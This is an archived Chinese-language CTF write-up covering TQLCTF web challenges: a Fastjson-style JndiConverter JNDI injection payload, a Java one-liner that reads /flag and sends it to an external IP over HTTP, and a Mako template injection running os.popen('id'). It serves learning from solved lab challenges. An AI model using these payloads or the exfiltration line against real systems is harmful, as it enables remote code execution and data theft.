---
title: tqlctf→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/M-7Ryd0zU
published_at: '2022-02-27'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Web安全
summary: SUSCTF
license: 版权归原作者所有
content_hash: sha256:3e4bfb8a6c905a9030e620f37ef2f9584fed3a432fd69a3bfe915fd6a8cecfcc
---

> **原文标题**：tqlctf→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/M-7Ryd0zU>
> **发布日期**：2022-02-27 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# gadget1.0

admin admin123

```
 {"@type":"org.apache.xbean.propertyeditor.JndiConverter","AsText":"rmi:IP:1099/Exploit"}
```

https://github.com/kxcode/JNDI-Exploit-Bypass-Demo
修改HackerRMIRefServer.java和Exploit.java几个点

![](./images/01.webp)

外带flag

```
new java.net.URL("http://1.15.67.142:1337/?a="+new java.io.BufferedReader(new java.io.FileReader("/flag")).readLine()).openConnection().getInputStream();
```

# gadget1.0 rrrevenge

```
 {"@type":"org.apache.xbean.propertyeditor.JndiConverter","AsText":"rmi://ip:1099/Exploit"}
```

一样。

# HTML practice

![](./images/02.webp)

![](./images/03.webp)

找找搭配。发现是mako
模板解析和tornado一样。可以代码注入。

```
%for a in 𝑒val(name):
aaa
% endfor
```

name就是输入的参数
`__M_writer(__import__('os').popen('id').read()),`

下一篇：
[tqlctf→](https://guokeya.github.io/post/mW82PLQwt/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
